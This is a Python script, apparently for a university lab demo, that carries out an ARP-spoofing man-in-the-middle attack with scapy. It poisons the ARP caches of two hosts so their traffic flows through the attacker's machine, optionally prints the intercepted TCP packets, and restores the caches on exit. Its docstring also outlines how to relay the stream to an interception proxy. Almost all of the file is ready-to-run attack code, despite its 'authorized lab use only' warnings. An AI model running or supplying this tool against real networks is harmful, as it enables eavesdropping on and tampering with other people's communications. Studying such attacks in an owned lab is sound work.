"""Real network interception by ARP spoofing (the MITM "breaks into the network").

AUTHORIZED LAB USE ONLY - run this only on your own 3-laptop test network for the
CS401 demo. ARP spoofing on a network you do not own is illegal.

What it does:
    * tells the SENDER that the attacker's MAC address owns the RECEIVER's IP
    * tells the RECEIVER that the attacker's MAC address owns the SENDER's IP
  so every packet between them is delivered to THIS laptop first (the MITM is now
  on the path). On exit it restores the real ARP entries.

Requirements (on the attacker laptop):
    * Windows: install Npcap (https://npcap.com) and run this as Administrator
    * pip install scapy            (added to requirements.txt)

Usage (attacker laptop C):
    python arp_spoof.py --sender 10.10.165.237 --receiver 10.10.165.238

Then make the intercepted TCP stream reach the SecureVoice MITM proxy. Two options:
  (A) Easiest for the demo: in the Sender app put the ATTACKER's IP as "Receiver IP"
      and run mitm_app.py (the proxy forwards to the real receiver). ARP spoofing
      then additionally proves the network-level interception.
  (B) Fully transparent: enable IP forwarding and redirect port 12347 to the local
      proxy with a tool such as netsh portproxy / WinDivert, then run mitm_app.py
      with the real receiver as its target. (See README.)

This script performs the ARP poisoning and (with --sniff) shows the intercepted
packets, which is the passive-capture proof.
"""
from __future__ import annotations

import argparse
import sys
import time

try:
    from scapy.all import ARP, Ether, conf, get_if_hwaddr, getmacbyip, sendp, srp, sniff
    HAVE_SCAPY = True
except Exception:
    HAVE_SCAPY = False


def mac_of(ip: str) -> str | None:
    m = getmacbyip(ip)
    if m:
        return m
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), timeout=3, retry=2, verbose=0)
    for _snt, rcv in ans:
        return rcv[Ether].src
    return None


def poison(target_ip, target_mac, spoof_ip, attacker_mac):
    """Tell target_ip that spoof_ip is at the attacker's MAC."""
    pkt = Ether(dst=target_mac, src=attacker_mac) / ARP(
        op=2, psrc=spoof_ip, hwsrc=attacker_mac, pdst=target_ip, hwdst=target_mac)
    sendp(pkt, verbose=0)


def restore(a_ip, a_mac, b_ip, b_mac):
    """Put the correct ARP entries back so the network heals."""
    for _ in range(5):
        sendp(Ether(dst=b_mac, src=a_mac) / ARP(op=2, psrc=a_ip, hwsrc=a_mac, pdst=b_ip, hwdst=b_mac),
              verbose=0)
        sendp(Ether(dst=a_mac, src=b_mac) / ARP(op=2, psrc=b_ip, hwsrc=b_mac, pdst=a_ip, hwdst=a_mac),
              verbose=0)


def main():
    ap = argparse.ArgumentParser(description="ARP spoofing MITM (authorized lab use only)")
    ap.add_argument("--sender", required=True, help="Sender/source IP (Laptop A)")
    ap.add_argument("--receiver", required=True, help="Receiver/destination IP (Laptop B)")
    ap.add_argument("--iface", default=None, help="network interface (optional)")
    ap.add_argument("--interval", type=float, default=2.0, help="seconds between poison rounds")
    ap.add_argument("--sniff", action="store_true", help="also print intercepted packets (passive proof)")
    ap.add_argument("--port", type=int, default=12357, help="app port to highlight when sniffing")
    args = ap.parse_args()

    if not HAVE_SCAPY:
        print("scapy is not installed / Npcap missing.\n"
              "  pip install scapy   and install Npcap from https://npcap.com, then run as Administrator.")
        return 1
    if args.iface:
        conf.iface = args.iface

    print(f"[*] confirm you are AUTHORIZED to test this network ({args.sender} <-> {args.receiver}).")
    try:
        attacker_mac = get_if_hwaddr(conf.iface)
        sender_mac = mac_of(args.sender)
        receiver_mac = mac_of(args.receiver)
    except Exception as exc:
        print(f"[!] could not read MAC addresses: {exc}")
        return 1
    if not sender_mac or not receiver_mac:
        print("[!] could not resolve both MAC addresses (are both hosts up and on this LAN?)")
        return 1
    print(f"[*] attacker {attacker_mac} | sender {args.sender}={sender_mac} | "
          f"receiver {args.receiver}={receiver_mac}")
    print("[*] poisoning... (Ctrl+C to stop and restore). Enable IP forwarding to relay traffic.")

    def show(pkt):
        if pkt.haslayer("TCP") and (pkt["TCP"].sport == args.port or pkt["TCP"].dport == args.port):
            print(f"    intercepted {pkt['IP'].src}:{pkt['TCP'].sport} -> "
                  f"{pkt['IP'].dst}:{pkt['TCP'].dport}  ({len(bytes(pkt['TCP'].payload))} B)")

    try:
        while True:
            poison(args.sender, sender_mac, args.receiver, attacker_mac)     # sender thinks we are receiver
            poison(args.receiver, receiver_mac, args.sender, attacker_mac)   # receiver thinks we are sender
            if args.sniff:
                sniff(timeout=args.interval, prn=show, store=0,
                      filter=f"tcp port {args.port}", iface=conf.iface)
            else:
                time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n[*] restoring ARP tables...")
        restore(args.sender, sender_mac, args.receiver, receiver_mac)
        print("[*] done.")
    return 0


if __name__ == "__main__":
    sys.exit(main())

